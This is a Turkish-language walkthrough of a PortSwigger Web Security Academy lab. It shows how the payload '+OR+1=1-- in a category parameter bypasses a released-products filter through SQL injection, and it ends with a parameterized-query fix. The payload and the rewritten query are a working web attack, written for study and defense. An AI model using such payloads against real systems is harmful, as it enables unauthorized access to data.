# SQL Injection: WHERE Clause ile Gizli Veri Çekme
**Platform:** PortSwigger Web Security Academy | **Zorluk:** Apprentice

## Özet
Ürün kategorisi filtresindeki `category` parametresi SQL sorgusuna filtrelenmeden eklendiği için yayınlanmamış ürünler de listelenebildi.

## Zafiyet ve Tespit
Kategori filtresi isteğini Burp Suite ile yakaladım (`GET /filter?category=Accessories`). Arka plandaki sorgunun şuna benzediğini varsaydım:

```sql
SELECT * FROM products WHERE category = 'Accessories' AND released = 1
```

`released = 1` yalnızca yayınlanmış ürünleri göstermek için var. Girdi doğrudan birleştirildiği için bu koşul devre dışı bırakılabilir.

## Payload
`category` değerini şununla değiştirdim:

```
'+OR+1=1--
```

Sorgu şuna dönüştü:

```sql
SELECT * FROM products WHERE category = '' OR 1=1--' AND released = 1
```

`OR 1=1` her satırı doğru yaptı, `--` ise `released = 1` kontrolünü yorum satırına çevirdi. Sonuç: gizli ürünler dahil tüm ürünler listelendi.

## Etki ve Önlem
**Etki:** Yayınlanmamış verilere yetkisiz erişim. UNION ile genişletilirse diğer tablolar da okunabilir.

**Önlem:** Parametreli sorgu kullanmak:

```python
cursor.execute("SELECT * FROM products WHERE category = %s AND released = 1", (category,))
```

**Araçlar:** Burp Suite (Proxy, Repeater)
